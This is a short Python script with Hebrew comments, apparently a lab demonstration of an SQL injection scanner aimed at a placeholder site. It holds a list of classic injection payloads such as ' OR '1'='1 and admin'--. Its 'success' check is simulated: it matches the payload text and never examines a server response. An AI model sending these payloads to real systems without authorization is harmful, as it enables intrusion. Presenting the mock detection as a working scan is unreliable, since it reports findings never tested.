import requests

# רשימה של "מטענים" (Payloads) לבדיקת הזרקת SQL
payloads = ["'", "''", "' OR '1'='1", '" OR "1"="1', "admin'--"]

def scan_url(url):
    print(f"[*] Scanning {url} for SQL Injection vulnerabilities...")
    
    for payload in payloads:
        # אנחנו מדמים שליחת בקשה לאתר עם המטען בתוך הפרמטר
        test_url = f"{url}?id={payload}"
        print(f"[!] Testing payload: {payload}")
        
        # כאן הסורק היה בודק אם התגובה מהשרת השתנתה או חזרה שגיאת SQL
        # לצורך המעבדה, אנחנו רק מדגימים את הלוגיקה
        if "1'='1" in payload:
            print(f"[SUCCESS] Potential SQL Injection found with payload: {payload}")

if __name__ == "__main__":
    target = "http://example-vulnerable-site.com/login"
    scan_url(target)